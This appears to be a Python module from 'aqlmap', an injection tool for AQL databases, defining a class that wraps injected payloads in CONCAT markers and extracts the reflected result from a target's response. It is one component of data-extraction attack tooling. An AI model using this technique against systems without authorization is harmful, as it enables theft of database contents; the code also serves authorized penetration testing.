"""Reflected extraction for responses without verbose errors."""

import re
from typing import Optional

from .base import ExtractionMethod


class ReflectedExtraction(ExtractionMethod):
    """Reflected extraction for responses without verbose errors (union-based style)."""
    
    BEGIN_MARKER = "aqlmap-begin"
    END_MARKER = "aqlmap-end"
    
    def wrap_payload(self, payload: str) -> str:
        """Wrap payload with CONCAT markers for reflected output.
        
        Args:
            payload: Raw AQL payload (e.g., CURRENT_DATABASE())
            
        Returns:
            str: Wrapped as CONCAT("aqlmap-begin", <payload>, "aqlmap-end")
        """
        return f'CONCAT("{self.BEGIN_MARKER}",{payload},"{self.END_MARKER}")'
    
    def extract_result(self, response: str) -> Optional[str]:
        """Extract data between markers from response.
        
        Args:
            response: Response from target
            
        Returns:
            Optional[str]: Extracted value or None
        """
        # Look for the markers in the response
        pattern = rf"{re.escape(self.BEGIN_MARKER)}(.*?){re.escape(self.END_MARKER)}"
        match = re.search(pattern, response, re.DOTALL)
        
        if match:
            return match.group(1)
        
        return None
